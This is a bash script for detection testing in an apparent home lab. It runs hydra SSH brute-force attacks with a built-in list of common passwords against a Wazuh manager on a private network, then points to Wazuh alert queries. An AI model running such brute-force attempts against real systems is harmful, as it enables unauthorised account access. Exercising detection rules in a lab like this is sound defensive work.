#!/usr/bin/env bash
# T1110 - Brute Force (SSH). RgPro home-lab use ONLY.
# Run this FROM the attacker VM against the Wazuh manager's SSH.
# Both hosts are mine and isolated on UTM's 192.168.64.0/24 network.
#
# Usage:  ./t1110-ssh-bruteforce.sh [target_ip]
# Default target: the manager (192.168.64.9).
set -euo pipefail

TARGET="${1:-192.168.64.9}"
WORDLIST="${WORDLIST:-$HOME/rgpro-passwords.txt}"

# Non-existent user on purpose: no account can be compromised, and it drives
# the cleanest Wazuh chain (5710 "non-existent user" -> 5712 "brute force").
USER_INVALID="admin"
# A real account, to also exercise the "valid user, wrong password" chain
# (5760 -> 5720 "multiple auth failures"). No real password is in the list.
USER_VALID="wazuh-manager"

if ! command -v hydra >/dev/null; then
  echo "hydra not found. Install it with:  sudo apt-get install -y hydra" >&2
  exit 1
fi

if [ ! -f "$WORDLIST" ]; then
  echo "Writing a small lab wordlist to $WORDLIST"
  cat > "$WORDLIST" <<'EOF'
password
123456
admin
letmein
root
qwerty
wazuh
changeme
ubuntu
toor
password123
welcome
P@ssw0rd
secret
iloveyou
monkey
dragon
abc123
test
master
EOF
fi

echo "=== Phase 1: non-existent user '$USER_INVALID' vs $TARGET ==="
# -t 4 parallel tasks (gentle on the emulated VM), -V prints every attempt.
# '|| true' so the script continues when hydra exits non-zero on no-login.
hydra -l "$USER_INVALID" -P "$WORDLIST" -t 4 -V -I "ssh://$TARGET" || true

echo
echo "=== Phase 2: valid user '$USER_VALID', wrong passwords, vs $TARGET ==="
hydra -l "$USER_VALID" -P "$WORDLIST" -t 4 -V -I "ssh://$TARGET" || true

echo
echo "Done. On the manager, review with:"
echo "  sudo wazuh-alerts --srcip <this-vm-ip> --since 15m"
echo "  sudo wazuh-alerts --mitre T1110 --since 15m"
